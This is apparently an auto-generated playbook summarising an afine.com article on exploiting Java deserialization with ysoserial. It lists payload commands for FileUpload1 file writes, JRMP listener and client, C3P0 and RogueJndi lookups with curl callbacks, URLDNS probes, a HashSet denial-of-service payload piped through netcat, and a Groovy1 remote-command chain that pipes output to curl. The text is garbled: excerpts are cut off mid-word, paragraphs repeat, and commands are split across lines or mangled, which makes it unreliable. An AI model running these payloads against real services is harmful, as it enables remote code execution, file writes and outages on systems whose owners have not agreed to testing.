# Testing and exploiting Java Deserialization

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CAAE0FB7B9E6FA62`
> Repository: url/afine-com-170330fc2d
> Original path: https://afine.com/testing-and-exploiting-java-deserialization-in-2021
> Source: https://afine.com/testing-and-exploiting-java-deserialization-in-2021
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** Testing And Exploiting Java Deserialization In 2021.html
**Difficulty:** 

## Description

Since 2015 when java deserialization was a major threat, lots of patches and improvements has been introduced. How to approach testing for java serialization to achieve best results? How do you use ysoserial properly? Learn it from the below article. The article is based on talks I gave recently on Polish conferences — OhMyHack, The Hack Summit and also OWASP Poland online meetup. There was not any new technique discovered, but I rather made a summary of current “state of art”. Moreover, I performed some reading of Ysoserial’s source code to see how each payload is meant to work, which also resulted in creating kind of guide to using Ysoserial. You can also find some practical tips I share b

## Concept

In order to re-create an object from its deserialized state, Java provides special function (or rather a set of functions), which has to be used on a deserialized object in order to be able to deserialize it which means, create an instance of that object on deserializing end. We’ll consider just ObjectInputStream.readObject() not to dive to deeply, but just keep in mind that this is not the only deserialization sink existing. readObject() alone is just responsible for creating (instantiating) the serialized object and not for checking what kind of object it is. Thus, if nobody takes extra care of security, then any object can be deserialized. As said previously, serialized object can be a ne

## Objective

Reproduce the documented solution for Testing and exploiting Java Deserialization and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 4.1 FileUpload, Wicket1
- 4.2 RMI-related payloads
- 4.2 RMI-related payloads (command 2)
- 4.2 RMI-related payloads (command 3)

## Tools

burpsuite, curl, netcat, python, file, dig

## Phases

### exploitation: 4.1 FileUpload, Wicket1

These are similar to each other. Serialized object relies on DiskFileItem class, which results in creating a file on remote OS. If you look at source code of e.g. FileUpload1, you’ll find the usage code’s comments. If remote classpath contains FileUpload / Wicket dependencies and is vulnerable to insecure deserialization, you can use following command to generate ysoserial’s payload: This will make the remote JVM to save a randomly named file with content CONTENTSOFTHEFILE in /tmp directory.

```javascript
java -jar ysoserial.jar FileUpload1 “write;/tmp;CONTENTSOFTHEFILE”
```

### analysis: 4.2 RMI-related payloads

There are two ysoserial payloads dedicated to exploitation of RMI Registries. However, after JEP290 remote exploitation of RMI Registries is a lot more difficult. These payloads were designed to be used together — JRMPListener opens a dummy RMI Registry and JRMPClient allowed for remote exploitation of it if the target JRE is not patched with JEP290. Also, JRMPListener can be used to host a payload ona rogue RMI Registry to be deserialized, and JRMPClient can be used against the target to connec

```javascript
java -cp ysoserial.exploit.JRMPListener
```

### analysis: 4.2 RMI-related payloads (command 2)

There are two ysoserial payloads dedicated to exploitation of RMI Registries. However, after JEP290 remote exploitation of RMI Registries is a lot more difficult. These payloads were designed to be used together — JRMPListener opens a dummy RMI Registry and JRMPClient allowed for remote exploitation of it if the target JRE is not patched with JEP290. Also, JRMPListener can be used to host a payload ona rogue RMI Registry to be deserialized, and JRMPClient can be used against the target to connec

```javascript
java -jar /root/Tools/ysoserial.jar JRMPClient 
127.0
.0
.1
:
1099
```

### analysis: 4.2 RMI-related payloads (command 3)

There are two ysoserial payloads dedicated to exploitation of RMI Registries. However, after JEP290 remote exploitation of RMI Registries is a lot more difficult. These payloads were designed to be used together — JRMPListener opens a dummy RMI Registry and JRMPClient allowed for remote exploitation of it if the target JRE is not patched with JEP290. Also, JRMPListener can be used to host a payload ona rogue RMI Registry to be deserialized, and JRMPClient can be used against the target to connec

```javascript
java -jar ysoserial.jar JRMPListener 
1199
```

### analysis: 4.3 Object Lookup payloads

Object Lookup is a Java feature related to Java Naming and Directory Interface. In short, it allows for retrieving (“looking up”) remote Objects from various sources. These sources can be LDAP directories, RMI Servers or HTTP Servers. Usually, this feature is abused against vulnerability class JNDI Injection, which you can read more about here and here. Payloads that rely on this attack vector needs you to host a malicious object on your side, and the deserializing end will perform a lookup of t

```javascript
java -jar ysoserial.jar C3P0 “http:
//127.0.0.1:9999/:SSRF" | nc -v 127.0.0.1 12345
```

### analysis: 4.3 Object Lookup payloads (command 2)

Object Lookup is a Java feature related to Java Naming and Directory Interface. In short, it allows for retrieving (“looking up”) remote Objects from various sources. These sources can be LDAP directories, RMI Servers or HTTP Servers. Usually, this feature is abused against vulnerability class JNDI Injection, which you can read more about here and here. Payloads that rely on this attack vector needs you to host a malicious object on your side, and the deserializing end will perform a lookup of t

```javascript
java -jar ysoserial.jar C3P0 “http:
//127.0.0.1:8000/:xExportObject" | nc -v 127.0.0.1 12345
```

### analysis: 4.3 Object Lookup payloads (command 3)

Object Lookup is a Java feature related to Java Naming and Directory Interface. In short, it allows for retrieving (“looking up”) remote Objects from various sources. These sources can be LDAP directories, RMI Servers or HTTP Servers. Usually, this feature is abused against vulnerability class JNDI Injection, which you can read more about here and here. Payloads that rely on this attack vector needs you to host a malicious object on your side, and the deserializing end will perform a lookup of t

```javascript
java -jar RogueJndi-
1.1
.jar -c “curl http:
//127.0.0.1:9999/rce"
```

### analysis: 4.4 URLDNS Payload

A very powerful payload in terms of blind testing. DNS Lookup is a feature of Java when handling serialized URL object crafted in a specific way. It’s powerful because that payload also does not require any additional libraries to work. Use it as This results in an DNS lookup. While it’s not much of an Impact, it’s a good way to confirm that insecure deserialization exist. If you do not have Burp Pro, you can use DNSChef to receive the DNS interaction. Note, that this payload is also designed ju

```javascript
java -jar /root/Tools/ysoserial.jar URLDNS “http:
//12345.burpcollaborator.net”
```

### analysis: 4.7 DoS payloads

Native JDK DoS PoC relies on a recursive HashSet. You can find the original one here, I just changed it a bit so it generates a serialized payload instead of deserializing itself instantly. You can download modified version of this payload here. The serialized payload, when sent to vulnerable TCP Server, causes resource consumption to spike. We generate the dos payload:

```javascript
javac SerialDOS.java && java SerialDOScat dos.ser | nc -v 
127.0
.0
.1
 
12345
```

### exploitation: 5.5 Shell commands not working

When constructing a command to be executed by ysoserial’s payload on Linux, you need to be aware that piping and output redirectors will not work. Also, if there are spaces in arguments to main commands arguments (like sh -c “python -c \”import pty…\””) This is because the final RCE sink, Java’s Runetime.exec() function, is not executed by bash itself, so typical bash features won’t be available. There’s a detailed explanation by CodeWhiteSec if you want to understand, why. If you want to execut

```javascript
java -jar /root/Tools/ysoserial.jar Groovy1 ‘sh -c $@|sh . echo id | curl http:
//localhost:1234'
```

**Expected:** output redirectors will not work.

**Fallback:** When constructing a command to be executed by ysoserial’s payload on Linux, you need to be aware that piping and output redirectors will not work.

## Source

- Repository: `url/afine-com-170330fc2d`
- Path: `https://afine.com/testing-and-exploiting-java-deserialization-in-2021`
- Commit: ``
- URL: https://afine.com/testing-and-exploiting-java-deserialization-in-2021

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
